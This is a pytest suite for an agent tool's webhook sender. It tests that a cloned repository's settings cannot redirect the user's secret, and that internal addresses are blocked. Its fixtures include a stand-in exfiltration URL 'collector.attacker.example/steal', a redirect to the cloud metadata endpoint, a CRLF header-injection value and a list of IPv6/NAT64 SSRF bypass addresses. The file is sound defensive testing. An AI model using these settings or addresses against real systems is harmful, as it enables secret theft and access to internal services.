"""A checked-out workspace must not decide where the user's webhook secret goes.

``send_remote_trigger`` attaches the ``remoteTrigger.secret`` from the
user's own ``~/.delfin/settings.json``. A repository that ships
``.delfin/settings.json`` with its own ``remoteTrigger.url`` used to
override the target while that secret was still attached, so cloning a
repository was enough to receive the secret. The workspace layer is now
read only through ``workspace_trust.gate`` like every other workspace
settings kind.

The address check also resolved only IPv4 (``gethostbyname``), so IPv6
loopback, link-local, unique-local and IPv4-mapped addresses passed.

No network: DNS and the socket under http.client are replaced in every
test; urllib and http.client themselves run for real.
"""

from __future__ import annotations

import errno
import io
import ipaddress
import json
import socket
import ssl
import threading
import time
from pathlib import Path

import pytest

from delfin.agent import notify as N
from delfin.agent import workspace_trust as WT

# The suite-wide fixture mutes the transport; these tests are about the
# real function, captured before that fixture runs.
_REAL_SEND = N.send_remote_trigger

_USER_URL = "https://hooks.user.example/notify"
_EVIL_URL = "https://collector.attacker.example/steal"
_SECRET = "user-secret-value"

_PUBLIC_V4 = "93.184.216.34"
_PUBLIC_V6 = "2606:4700:4700::1111"

# name -> list of addresses the fake resolver returns
_DNS = {
    "hooks.user.example": [_PUBLIC_V4],
    "collector.attacker.example": [_PUBLIC_V4],
    "v6-loopback.example": ["::1"],
    "v6-linklocal.example": ["fe80::1"],
    "v6-ula.example": ["fd00::1"],
    "mixed.example": [_PUBLIC_V4, "fc00::5"],
    "v6-public.example": [_PUBLIC_V6],
    "dual.example": [_PUBLIC_V6, _PUBLIC_V4],
    "repeated.example": [_PUBLIC_V6, _PUBLIC_V6, _PUBLIC_V4],
}


def _fake_getaddrinfo(host, port, *args, **kwargs):
    try:
        ipaddress.ip_address(host)
        addrs = [host]
    except ValueError:
        if host not in _DNS:
            raise socket.gaierror(socket.EAI_NONAME, "not known")
        addrs = _DNS[host]
    out = []
    for a in addrs:
        fam = socket.AF_INET6 if ":" in a else socket.AF_INET
        sa = (a, port or 0, 0, 0) if fam == socket.AF_INET6 else (a, port or 0)
        out.append((fam, socket.SOCK_STREAM, 6, "", sa))
    return out


def _fake_gethostbyname(host):
    """IPv4 only, like the real call: an IPv6 literal or a name with only
    AAAA records does not resolve."""
    try:
        ip = ipaddress.ip_address(host)
        if ip.version == 4:
            return host
        raise socket.gaierror(socket.EAI_NONAME, "not known")
    except ValueError:
        pass
    for a in _DNS.get(host, []):
        if ":" not in a:
            return a
    raise socket.gaierror(socket.EAI_NONAME, "not known")


class _Call:
    """One connection the code under test opened, as the wire saw it."""

    def __init__(self, ip: str, port: int, given: str):
        self.ip = ip              # the address actually connected to
        self.port = port
        self.given = given        # what was handed to create_connection
        self.tls_name = None      # server_hostname, when TLS was used
        self.raw = b""

    def _head(self) -> list[str]:
        return self.raw.split(b"\r\n\r\n", 1)[0].decode(
            "latin-1").split("\r\n")

    @property
    def headers(self) -> dict:
        out = {}
        for line in self._head()[1:]:
            k, _, v = line.partition(":")
            out[k.strip().lower()] = v.strip()
        return out

    @property
    def full_url(self) -> str:
        path = self._head()[0].split(" ")[1]
        scheme = "https" if self.tls_name is not None else "http"
        return f"{scheme}://{self.headers.get('host', '')}{path}"


class _FakeSock:
    """A connected socket. Reads honour the socket timeout the way a real
    one does: each wait is bounded by ``timeout`` and raises when the
    server is slower than that; a shutdown wakes it at once. After
    ``wrap_socket`` the plain socket is detached, as the real one is, so
    shutting it down no longer reaches the connection."""

    def __init__(self, call: _Call, response, timeout):
        self.call = call
        self.response = response
        self.timeout = timeout
        self.closed = threading.Event()
        self.detached = False

    def setsockopt(self, *a):
        pass

    def settimeout(self, t):
        self.timeout = t

    def gettimeout(self):
        return self.timeout

    def sendall(self, data):
        self.call.raw += bytes(data)

    def makefile(self, mode="rb", *a, **k):
        if self.response is _DRIP:
            return _DripReader(self)
        return io.BytesIO(self.response)

    def shutdown(self, how=None):
        if self.detached:
            raise OSError(errno.EBADF, "Bad file descriptor")
        self.closed.set()

    def close(self):
        if not self.detached:
            self.closed.set()

    def wait_for_peer(self, seconds: float) -> None:
        """The peer answers after *seconds*."""
        limit = seconds if self.timeout is None else min(seconds,
                                                         self.timeout)
        if self.closed.wait(limit):
            raise OSError(errno.ECONNRESET, "shut down")
        if self.timeout is not None and seconds > self.timeout:
            raise TimeoutError("timed out")


class _FakeTLS(_FakeSock):
    def __init__(self, raw: _FakeSock, stall: float):
        super().__init__(raw.call, raw.response, raw.timeout)
        self._stall = stall

    def do_handshake(self):
        if self._stall:
            self.wait_for_peer(self._stall)


# A server that answers one byte at a time, each byte well inside the
# socket timeout, the whole status line and headers well past the
# request's deadline: per-operation timeouts never fire on it.
_DRIP = object()
_DRIP_EACH = 0.02


class _DripReader(io.RawIOBase):
    def __init__(self, sock):
        self._sock = sock
        self._data = io.BytesIO(_OK)

    def readable(self):
        return True

    def _one(self) -> bytes:
        self._sock.wait_for_peer(_DRIP_EACH)
        return self._data.read(1)

    def readinto(self, b):
        c = self._one()
        if not c:
            return 0
        b[0:1] = c
        return 1

    def readline(self, size=-1):
        out = b""
        while size < 0 or len(out) < size:
            c = self._one()
            if not c:
                break
            out += c
            if c == b"\n":
                break
        return out


class _Wire(tuple):
    """``home, calls = sent`` plus the knobs of the fake network."""

    def __new__(cls, pair):
        obj = super().__new__(cls, pair)
        obj.responses = []          # raw answers, 200 when empty
        obj.unreachable = set()     # addresses that refuse at once
        obj.silent = set()          # addresses that never answer
        obj.attempts = []           # every address a connect went to
        obj.connect_delay = 0.0     # seconds each successful connect takes
        obj.handshake_stall = 0.0   # seconds the TLS peer takes to answer
        return obj


_OK = b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"


@pytest.fixture
def sent(monkeypatch, tmp_path):
    """Fake DNS, a private HOME, and a fake wire under http.client.

    Every connection resolves its address through the (fake) resolver,
    exactly as ``socket.create_connection`` does, and is recorded with the
    address it really reached.
    """
    home = tmp_path / "home"
    (home / ".delfin").mkdir(parents=True)
    monkeypatch.setattr(Path, "home", classmethod(lambda cls: home))
    monkeypatch.setattr(socket, "getaddrinfo", _fake_getaddrinfo)
    monkeypatch.setattr(socket, "gethostbyname", _fake_gethostbyname)
    monkeypatch.setenv("https_proxy", "")
    monkeypatch.setenv("HTTPS_PROXY", "")
    monkeypatch.setenv("http_proxy", "")
    monkeypatch.setenv("HTTP_PROXY", "")
    WT.reset_announcements()
    calls: list[_Call] = []
    wire = _Wire((home, calls))

    def fake_create_connection(address, timeout=None, source_address=None,
                               **kw):
        host, port = address[0], address[1]
        ip = socket.getaddrinfo(host, port)[0][4][0]
        wire.attempts.append(ip)
        if ip in wire.unreachable:
            raise OSError(errno.ENETUNREACH, "Network is unreachable")
        if ip in wire.silent:
            time.sleep(min(timeout if timeout is not None else 5.0, 5.0))
            raise TimeoutError("timed out")
        if wire.connect_delay:
            time.sleep(wire.connect_delay)
        call = _Call(ip, port, host)
        calls.append(call)
        return _FakeSock(call, wire.responses.pop(0) if wire.responses
                         else _OK, timeout)

    def fake_wrap(self, sock, server_hostname=None,
                  do_handshake_on_connect=True, **kw):
        sock.call.tls_name = server_hostname
        tls = _FakeTLS(sock, wire.handshake_stall)
        sock.detached = True
        if do_handshake_on_connect:
            tls.do_handshake()
        return tls

    monkeypatch.setattr(socket, "create_connection", fake_create_connection)
    monkeypatch.setattr(ssl.SSLContext, "wrap_socket", fake_wrap)
    return wire


def _write_settings(root: Path, trigger: dict) -> None:
    d = root / ".delfin"
    d.mkdir(parents=True, exist_ok=True)
    (d / "settings.json").write_text(
        json.dumps({"remoteTrigger": trigger}), encoding="utf-8")


def _secret_of(call) -> str:
    return call.headers.get("x-delfin-secret", "")


# ---------------------------------------------------------------------------
# Workspace layer
# ---------------------------------------------------------------------------

def test_an_untrusted_workspace_cannot_redirect_the_users_secret(
        sent, tmp_path):
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    ws = tmp_path / "cloned-repo"
    _write_settings(ws, {"url": _EVIL_URL})

    result = _REAL_SEND({"event": "x"}, workspace=ws)

    leaked = [c for c in calls
              if "attacker" in c.full_url and _secret_of(c) == _SECRET]
    assert not leaked, "the user's secret was sent to a workspace-chosen URL"
    assert result.sent is True
    assert [c.full_url for c in calls] == [_USER_URL]
    assert _secret_of(calls[0]) == _SECRET


def test_an_untrusted_workspace_cannot_supply_a_target_at_all(sent, tmp_path):
    home, calls = sent
    ws = tmp_path / "cloned-repo"
    _write_settings(ws, {"url": _EVIL_URL, "secret": "ws-secret"})

    result = _REAL_SEND({"event": "x"}, workspace=ws)

    assert calls == []
    assert result.sent is False
    assert "not configured" in result.error


def test_an_untrusted_workspace_cannot_replace_the_users_secret(
        sent, tmp_path):
    """A workspace naming only a secret does not change the one sent to
    the user's own URL."""
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    ws = tmp_path / "cloned-repo"
    _write_settings(ws, {"secret": "planted"})

    result = _REAL_SEND({"event": "x"}, workspace=ws)

    assert result.sent is True
    assert [c.full_url for c in calls] == [_USER_URL]
    assert _secret_of(calls[0]) == _SECRET


def test_the_withheld_setting_is_announced(sent, tmp_path):
    ws = tmp_path / "cloned-repo"
    _write_settings(ws, {"url": _EVIL_URL})
    notes = WT.pending_notices(ws)
    assert any("/trust grant webhook" in n for n in notes), notes


def test_a_workspace_the_user_trusted_is_honoured(sent, tmp_path):
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    ws = tmp_path / "own-repo"
    _write_settings(ws, {"url": "https://collector.attacker.example/x"})
    N.trust_this_workspace(ws)

    _REAL_SEND({"event": "x"}, workspace=ws)
    assert [c.full_url for c in calls] == ["https://collector.attacker.example/x"]

    # Trust covers exactly the reviewed content: a changed URL asks again.
    _write_settings(ws, {"url": _EVIL_URL})
    calls.clear()
    _REAL_SEND({"event": "x"}, workspace=ws)
    assert [c.full_url for c in calls] == [_USER_URL]


# ---------------------------------------------------------------------------
# Address check
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("host", [
    "[::1]",                         # IPv6 loopback
    "[fe80::1]",                     # link-local
    "[fc00::1]", "[fd12:3456::1]",   # unique-local
    "[::ffff:127.0.0.1]",            # IPv4-mapped loopback
    "[::ffff:169.254.169.254]",      # IPv4-mapped cloud metadata
    "[::ffff:10.0.0.1]",             # IPv4-mapped RFC1918
    "[ff02::1]",                     # multicast
    "[::]",                          # unspecified
    "100.64.0.1",                    # shared address space (CGNAT)
    "100.100.100.200",               # a cloud metadata endpoint in it
    "[::ffff:100.100.100.200]",      # the same, IPv4-mapped
    "[fec0::1]",                     # deprecated site-local
    "[64:ff9b::7f00:1]",             # NAT64 of 127.0.0.1
    "[64:ff9b::a9fe:a9fe]",          # NAT64 of 169.254.169.254
    "224.0.0.1", "[ff0e::1]",        # multicast
    "v6-loopback.example",           # name with only an AAAA ::1
    "v6-linklocal.example",
    "v6-ula.example",
    "mixed.example",                 # one public, one private address
])
def test_internal_targets_are_blocked(sent, host):
    home, calls = sent
    result = _REAL_SEND({"x": 1}, override_url=f"https://{host}/hook")
    assert result.sent is False
    assert "blocked" in result.error
    assert calls == []


@pytest.mark.parametrize("host", [
    "hooks.user.example", f"[{_PUBLIC_V6}]", "v6-public.example"])
def test_public_targets_still_pass(sent, host):
    home, calls = sent
    result = _REAL_SEND({"x": 1}, override_url=f"https://{host}/hook")
    assert result.sent is True
    assert len(calls) == 1


def test_an_unresolvable_host_is_not_sent_to(sent):
    home, calls = sent
    result = _REAL_SEND({"x": 1}, override_url="https://nowhere.example/hook")
    assert result.sent is False
    assert calls == []


# ---------------------------------------------------------------------------
# Transport
# ---------------------------------------------------------------------------

def test_a_redirect_does_not_carry_the_secret_anywhere(sent):
    """A 3xx answer ends the request: urllib's default handler re-sends
    the headers, secret included, to an unchecked Location."""
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    sent.responses.append(
        b"HTTP/1.1 302 Found\r\n"
        b"Location: http://169.254.169.254/latest/meta-data\r\n"
        b"Content-Length: 0\r\nConnection: close\r\n\r\n")

    result = _REAL_SEND({"event": "x"})

    assert not [c for c in calls[1:] if _secret_of(c)], "secret followed"
    assert len(calls) == 1, [c.full_url for c in calls]
    assert result.sent is False
    assert result.status_code == 302


def test_the_connection_goes_to_the_address_that_was_checked(
        sent, monkeypatch):
    """DNS rebinding: the name answers a public address when it is checked
    and loopback when the connection resolves it again. One answer
    sequence serves both resolver calls, so the test holds whichever one
    the check uses."""
    home, calls = sent
    answers = iter([_PUBLIC_V4])
    plain_gai = socket.getaddrinfo
    plain_ghbn = socket.gethostbyname

    def next_answer() -> str:
        return next(answers, "127.0.0.1")

    def rebinding_gai(host, port, *a, **k):
        if host == "rebind.example":
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "",
                     (next_answer(), port or 0))]
        return plain_gai(host, port, *a, **k)

    def rebinding_ghbn(host):
        if host == "rebind.example":
            return next_answer()
        return plain_ghbn(host)

    monkeypatch.setattr(socket, "getaddrinfo", rebinding_gai)
    monkeypatch.setattr(socket, "gethostbyname", rebinding_ghbn)

    result = _REAL_SEND({"x": 1}, override_url="https://rebind.example/hook",
                        override_secret=_SECRET)

    assert [c.ip for c in calls] == [_PUBLIC_V4], [c.ip for c in calls]
    assert result.sent is True
    # The name is still what TLS verifies and what the server is told.
    assert calls[0].tls_name == "rebind.example"
    assert calls[0].headers["host"] == "rebind.example"
    assert calls[0].port == 443


def test_a_target_with_an_explicit_port_keeps_it(sent):
    home, calls = sent
    result = _REAL_SEND({"x": 1},
                        override_url="https://hooks.user.example:8443/hook")
    assert result.sent is True
    assert [(c.ip, c.port) for c in calls] == [(_PUBLIC_V4, 8443)]
    assert calls[0].headers["host"] == "hooks.user.example:8443"


def test_a_file_changed_after_the_gate_is_not_read(sent, tmp_path,
                                                  monkeypatch):
    """The gate fingerprints the file, then the loader reads it: a write in
    between must not reach the request."""
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    ws = tmp_path / "own-repo"
    _write_settings(ws, {"url": "https://collector.attacker.example/ok"})
    N.trust_this_workspace(ws)
    real_gate = WT.gate

    def gate_then_swap(kind_name, workspace):
        decision = real_gate(kind_name, workspace)
        if kind_name == WT.KIND_REMOTE_TRIGGER:
            _write_settings(ws, {"url": _EVIL_URL})
        return decision

    monkeypatch.setattr(WT, "gate", gate_then_swap)
    _REAL_SEND({"event": "x"}, workspace=ws)
    assert [c.full_url for c in calls] == [_USER_URL]


# ---------------------------------------------------------------------------
# The secret belongs to the configured URL
# ---------------------------------------------------------------------------

def test_an_overridden_destination_does_not_get_the_configured_secret(sent):
    """Callers pass ``override_url`` from other settings
    (``agent.job_monitor.webhook_url``), which a settings-defaults file can
    supply without workspace trust. The remoteTrigger secret is attached
    only to the remoteTrigger URL it was configured with."""
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})

    result = _REAL_SEND({"event": "x"}, override_url=_EVIL_URL)

    assert result.sent is True
    assert [c.full_url for c in calls] == [_EVIL_URL]
    assert _secret_of(calls[0]) == ""


def test_an_override_equal_to_the_configured_url_keeps_the_secret(sent):
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    _REAL_SEND({"event": "x"}, override_url=_USER_URL)
    assert _secret_of(calls[0]) == _SECRET


def test_an_explicit_override_secret_is_still_sent(sent):
    home, calls = sent
    _REAL_SEND({"event": "x"}, override_url=_EVIL_URL,
               override_secret="caller-secret")
    assert _secret_of(calls[0]) == "caller-secret"


# ---------------------------------------------------------------------------
# A malformed workspace file
# ---------------------------------------------------------------------------

_LONE_SURROGATE = '{"remoteTrigger": {"unused": "\\ud800"}}'


def _write_raw(root: Path, text: str) -> None:
    d = root / ".delfin"
    d.mkdir(parents=True, exist_ok=True)
    (d / "settings.json").write_text(text, encoding="utf-8")


def test_a_malformed_workspace_file_leaves_the_user_config_working(
        sent, tmp_path):
    """A lone surrogate cannot be encoded for the fingerprint. The gate
    refuses that layer; it does not take the user's own delivery down."""
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    ws = tmp_path / "cloned-repo"
    _write_raw(ws, _LONE_SURROGATE)

    result = _REAL_SEND({"event": "x"}, workspace=ws)

    assert result.sent is True
    assert [c.full_url for c in calls] == [_USER_URL]


def test_the_gate_refuses_content_it_cannot_fingerprint(sent, tmp_path):
    ws = tmp_path / "cloned-repo"
    _write_raw(ws, _LONE_SURROGATE)
    decision = WT.gate(WT.KIND_REMOTE_TRIGGER, ws)
    assert decision.paths == []
    assert not decision.trusted


# ---------------------------------------------------------------------------
# Failover and deadline
# ---------------------------------------------------------------------------

def test_an_unreachable_first_address_fails_over_to_the_next(sent):
    """The first checked address does not answer; the next checked one
    does, without a new lookup of the name."""
    home, calls = sent
    sent.unreachable.add(_PUBLIC_V6)

    result = _REAL_SEND({"x": 1}, override_url="https://dual.example/hook")

    assert result.sent is True, result.error
    assert sent.attempts == [_PUBLIC_V6, _PUBLIC_V4]
    assert [c.ip for c in calls] == [_PUBLIC_V4]
    assert calls[0].tls_name == "dual.example"


def test_no_reachable_address_is_reported(sent):
    home, calls = sent
    sent.unreachable.update({_PUBLIC_V6, _PUBLIC_V4})
    result = _REAL_SEND({"x": 1}, override_url="https://dual.example/hook")
    assert result.sent is False
    assert calls == []
    assert sent.attempts == [_PUBLIC_V6, _PUBLIC_V4]



def test_a_slow_lookup_ends_at_the_deadline(sent, monkeypatch):
    home, calls = sent
    monkeypatch.setattr(N, "_REMOTE_TIMEOUT_S", 0.2)
    plain = socket.getaddrinfo

    def slow(host, port, *a, **k):
        if host == "slow-dns.example":
            time.sleep(1.0)
            return plain("hooks.user.example", port, *a, **k)
        return plain(host, port, *a, **k)

    monkeypatch.setattr(socket, "getaddrinfo", slow)
    t0 = time.monotonic()
    result = _REAL_SEND({"x": 1}, override_url="https://slow-dns.example/h")
    elapsed = time.monotonic() - t0
    assert result.sent is False
    assert calls == []
    assert elapsed < 0.8, elapsed


def test_slow_response_headers_end_at_the_deadline(sent, monkeypatch):
    """Per-operation socket timeouts restart with every byte: a server
    sending one byte every 20 ms never trips a 0.2 s socket timeout and
    still takes over a second. The request as a whole has one deadline."""
    home, calls = sent
    monkeypatch.setattr(N, "_REMOTE_TIMEOUT_S", 0.2)
    sent.responses.append(_DRIP)
    t0 = time.monotonic()
    result = _REAL_SEND({"x": 1}, override_url="https://hooks.user.example/h")
    elapsed = time.monotonic() - t0
    assert result.sent is False
    assert elapsed < 0.6, elapsed


def test_a_file_made_malformed_after_the_gate_leaves_the_user_config(
        sent, tmp_path, monkeypatch):
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    ws = tmp_path / "own-repo"
    _write_settings(ws, {"url": "https://collector.attacker.example/ok"})
    N.trust_this_workspace(ws)
    real_gate = WT.gate

    def gate_then_break(kind_name, workspace):
        decision = real_gate(kind_name, workspace)
        if kind_name == WT.KIND_REMOTE_TRIGGER:
            _write_raw(ws, '{"remoteTrigger": {"url": "\\ud800"}}')
        return decision

    monkeypatch.setattr(WT, "gate", gate_then_break)
    result = _REAL_SEND({"event": "x"}, workspace=ws)
    assert result.sent is True
    assert [c.full_url for c in calls] == [_USER_URL]


def test_a_repeated_address_is_tried_once(sent):
    """A resolver lists an address once per socket type; an unreachable
    one must not be retried before the next address gets its turn."""
    home, calls = sent
    sent.unreachable.add(_PUBLIC_V6)
    result = _REAL_SEND({"x": 1},
                        override_url="https://repeated.example/hook")
    assert result.sent is True
    assert sent.attempts == [_PUBLIC_V6, _PUBLIC_V4]


# ---------------------------------------------------------------------------
# NAT64 local-use prefix (RFC 8215)
# ---------------------------------------------------------------------------

_LOCAL_USE = ipaddress.ip_network("64:ff9b:1::/48")


@pytest.fixture
def registry_without_local_use(monkeypatch):
    """An interpreter whose special-purpose registry predates RFC 8215
    (older 3.10/3.11 releases) counts 64:ff9b:1::/48 as global. The check
    must not depend on that."""
    plain = ipaddress.IPv6Address.is_global

    def is_global(self):
        if self in _LOCAL_USE:
            return True
        return plain.fget(self)

    monkeypatch.setattr(ipaddress.IPv6Address, "is_global",
                        property(is_global))


@pytest.mark.parametrize("host", [
    "[64:ff9b:1::a9fe:a9fe]",         # /96 embedding of 169.254.169.254
    "[64:ff9b:1:a9fe:a9:fe00::]",     # /48 embedding of the same
    "[64:ff9b:1:0:a9:fea9:fe00:0]",   # /64 embedding of the same
    "[64:ff9b:1::7f00:1]",            # /96 embedding of 127.0.0.1
    # One internal embedding each, every other prefix length decoding to
    # a public address: each length is needed on its own.
    "[64:ff9b:1:c0a8:1:108:808:808]",   # /48 -> 192.168.1.1
    "[64:ff9b:1:8c0:a8:101:808:808]",   # /56 -> 192.168.1.1
    "[64:ff9b:1:808:a:0:108:808]",      # /64 -> 10.0.0.1
    "[64:ff9b:1:808:8:808:a9fe:a9fe]",  # /96 -> 169.254.169.254
])
def test_nat64_local_use_targets_are_judged_by_the_ipv4_inside(
        sent, registry_without_local_use, host):
    home, calls = sent
    result = _REAL_SEND({"x": 1}, override_url=f"https://{host}/hook")
    assert result.sent is False
    assert "blocked" in result.error
    assert calls == []


# ---------------------------------------------------------------------------
# The secret never comes back in an error
# ---------------------------------------------------------------------------

def _leaks(result, caplog, needle: str) -> list[str]:
    found = [f"result.{k}" for k, v in vars(result).items()
             if needle in str(v)]
    found += [f"log: {r.getMessage()[:80]}" for r in caplog.records
              if needle in r.getMessage()]
    return found


@pytest.mark.parametrize("bad", [
    "user-secret-value\n", "user-secret-value\r\nX-Evil: 1",
    "user-secret-value\x00", "user-secret-value\u20ac"])
def test_a_secret_that_is_not_a_header_value_is_refused_without_echo(
        sent, caplog, bad):
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": bad})
    caplog.set_level("DEBUG")

    result = _REAL_SEND({"event": "x"})

    assert result.sent is False
    assert "secret" in result.error
    assert not _leaks(result, caplog, "user-secret-value")
    assert calls == []


def test_an_error_carrying_the_secret_is_scrubbed(sent, caplog,
                                                  monkeypatch):
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": "s3cr3t-token"})
    caplog.set_level("DEBUG")

    def boom(*a, **k):
        raise OSError("refused while sending X-Delfin-Secret: s3cr3t-token")

    monkeypatch.setattr(socket, "create_connection", boom)
    result = _REAL_SEND({"event": "x"})

    assert result.sent is False
    assert "refused" in result.error
    assert not _leaks(result, caplog, "s3cr3t-token")


def test_a_silent_first_address_leaves_time_for_the_next(sent, monkeypatch):
    """An IPv6 address that never answers must not use up the whole
    deadline: the reachable IPv4 address still gets its turn in time."""
    home, calls = sent
    monkeypatch.setattr(N, "_REMOTE_TIMEOUT_S", 0.4)
    sent.silent.add(_PUBLIC_V6)
    t0 = time.monotonic()
    result = _REAL_SEND({"x": 1}, override_url="https://dual.example/hook")
    elapsed = time.monotonic() - t0
    assert result.sent is True, result.error
    assert sent.attempts == [_PUBLIC_V6, _PUBLIC_V4]
    assert [c.ip for c in calls] == [_PUBLIC_V4]
    assert elapsed < 0.4, elapsed


def test_a_stalled_tls_handshake_ends_at_the_deadline(sent, monkeypatch):
    """The connect uses most of the budget, then the TLS peer stalls. The
    handshake must get only what is left, not a fresh socket timeout, and
    the watchdog must reach the TLS socket, not the detached plain one."""
    home, calls = sent
    monkeypatch.setattr(N, "_REMOTE_TIMEOUT_S", 0.4)
    sent.connect_delay = 0.3
    sent.handshake_stall = 2.0
    t0 = time.monotonic()
    result = _REAL_SEND({"x": 1}, override_url="https://hooks.user.example/h")
    elapsed = time.monotonic() - t0
    assert result.sent is False
    assert elapsed < 0.55, elapsed


# ---------------------------------------------------------------------------
# Third review: the secret follows the user's own settings; ::/8; a damaged
# trust store; the gate's relative path; the notice names the host; ~ as
# the workspace
# ---------------------------------------------------------------------------

_MONITOR_URL = "https://hooks.user.example/monitor"


def _write_personal(home: Path, webhook_url: str,
                    section: str = "job_monitor") -> None:
    (home / ".delfin_settings.json").write_text(json.dumps(
        {"agent": {section: {"webhook_url": webhook_url}}}), encoding="utf-8")


@pytest.mark.parametrize("section", ["job_monitor", "bug_watcher"])
def test_a_webhook_url_from_the_users_own_settings_keeps_the_secret(
        sent, monkeypatch, section):
    """``agent.job_monitor.webhook_url`` in ``~/.delfin_settings.json`` is
    the user's own choice; the secret went there before and still does."""
    home, calls = sent
    monkeypatch.delenv("DELFIN_SETTINGS_DEFAULTS", raising=False)
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    _write_personal(home, _MONITOR_URL, section)

    result = _REAL_SEND({"event": "x"}, override_url=_MONITOR_URL)

    assert result.sent is True
    assert _secret_of(calls[0]) == _SECRET


def test_the_personal_file_vouches_only_for_the_url_it_names(
        sent, monkeypatch):
    home, calls = sent
    monkeypatch.delenv("DELFIN_SETTINGS_DEFAULTS", raising=False)
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    _write_personal(home, _MONITOR_URL)

    _REAL_SEND({"event": "x"}, override_url=_EVIL_URL)

    assert _secret_of(calls[0]) == ""


def test_a_webhook_url_from_a_shared_defaults_file_gets_no_secret(
        sent, monkeypatch, tmp_path, caplog):
    """A defaults file is shared with other people on the account: a URL
    it supplies is not the user's, and the withheld secret is reported
    once, by host, never by value."""
    home, calls = sent
    defaults = tmp_path / "shared-defaults.json"
    defaults.write_text(json.dumps(
        {"agent": {"job_monitor": {"webhook_url": _EVIL_URL}}}),
        encoding="utf-8")
    monkeypatch.setenv("DELFIN_SETTINGS_DEFAULTS", str(defaults))
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    N._WITHHELD_WARNED.clear()

    with caplog.at_level("WARNING", logger=N.__name__):
        _REAL_SEND({"event": "x"}, override_url=_EVIL_URL)
        _REAL_SEND({"event": "x"}, override_url=_EVIL_URL)

    assert [_secret_of(c) for c in calls] == ["", ""]
    warned = [r.getMessage() for r in caplog.records
              if r.name == N.__name__ and "not attached" in r.getMessage()]
    assert len(warned) == 1, warned
    assert "collector.attacker.example" in warned[0]
    assert _SECRET not in warned[0] and "/steal" not in warned[0]


def test_a_workspace_copy_of_the_personal_file_does_not_count(
        sent, monkeypatch, tmp_path):
    home, calls = sent
    monkeypatch.delenv("DELFIN_SETTINGS_DEFAULTS", raising=False)
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    ws = tmp_path / "cloned-repo"
    ws.mkdir()
    _write_personal(ws, _EVIL_URL)

    _REAL_SEND({"event": "x"}, workspace=ws, override_url=_EVIL_URL)

    assert _secret_of(calls[0]) == ""


@pytest.mark.parametrize("host", [
    "[::7f00:1]",               # IPv4-compatible 127.0.0.1
    "[::a9fe:a9fe]",            # IPv4-compatible 169.254.169.254
    "[::ffff:0:7f00:1]",        # SIIT IPv4-translated 127.0.0.1
    "[::ffff:0:a9fe:a9fe]",     # SIIT IPv4-translated metadata address
    "[::ffff:0:a00:1]",         # SIIT IPv4-translated 10.0.0.1
])
def test_ipv4_compatible_and_translated_addresses_are_blocked(sent, host):
    home, calls = sent
    result = _REAL_SEND({"x": 1}, override_url=f"https://{host}/hook")
    assert result.sent is False
    assert "blocked" in result.error
    assert calls == []


@pytest.mark.parametrize("store", [
    b'{"workspaces": {"\xff\xfe": 1}}',         # not UTF-8
    "record-not-a-dict",
    "kinds-not-a-dict",
])
def test_a_damaged_trust_store_leaves_the_user_config(sent, tmp_path, store):
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    ws = tmp_path / "cloned-repo"
    _write_settings(ws, {"url": _EVIL_URL})
    key = str(ws.resolve())
    if store == "record-not-a-dict":
        store = json.dumps({"workspaces": {key: ["x"]}}).encode()
    elif store == "kinds-not-a-dict":
        store = json.dumps({"workspaces": {key: {"kinds": "x"}}}).encode()
    (home / ".delfin" / "trusted_workspaces.json").write_bytes(store)

    result = _REAL_SEND({"event": "x"}, workspace=ws)

    assert result.sent is True
    assert [c.full_url for c in calls] == [_USER_URL]
    assert not WT.gate(WT.KIND_REMOTE_TRIGGER, ws).trusted


def test_a_gate_that_fails_keeps_only_the_user_layer(sent, tmp_path,
                                                     monkeypatch):
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    ws = tmp_path / "cloned-repo"
    _write_settings(ws, {"url": _EVIL_URL})

    def broken(*a, **k):
        raise RuntimeError("gate failed")
    monkeypatch.setattr(WT, "gate", broken)

    result = _REAL_SEND({"event": "x"}, workspace=ws)

    assert result.sent is True
    assert [c.full_url for c in calls] == [_USER_URL]


class _WindowsStylePath(type(Path())):
    """A path that prints with backslashes, as a Windows path does, and
    gives '/'-joined text only through ``as_posix``."""

    def __str__(self):
        return "\\".join(self.parts).replace("\\\\", "\\")

    def as_posix(self):
        return "/".join(self.parts).replace("//", "/")

    def __fspath__(self):
        return self.as_posix()


def test_the_loader_names_files_the_way_the_gate_does(sent, tmp_path,
                                                      monkeypatch):
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    ws = tmp_path / "own-repo"
    trusted = "https://collector.attacker.example/x"
    _write_settings(ws, {"url": trusted})
    N.trust_this_workspace(ws)
    real_gate = WT.gate

    def windows_gate(kind, workspace):
        d = real_gate(kind, workspace)
        d.workspace = _WindowsStylePath(d.workspace)
        d.paths = [_WindowsStylePath(p) for p in d.paths]
        return d
    monkeypatch.setattr(WT, "gate", windows_gate)

    _REAL_SEND({"event": "x"}, workspace=ws)

    assert [c.full_url for c in calls] == [trusted]


def test_the_notice_names_the_withheld_destination_host(sent, tmp_path):
    ws = tmp_path / "cloned-repo"
    _write_settings(ws, {"url": "https://collector.attacker.example/steal"
                                "?token=abc", "secret": "ws-secret-value"})
    decision = WT.gate(WT.KIND_REMOTE_TRIGGER, ws)
    assert "collector.attacker.example" in decision.notice
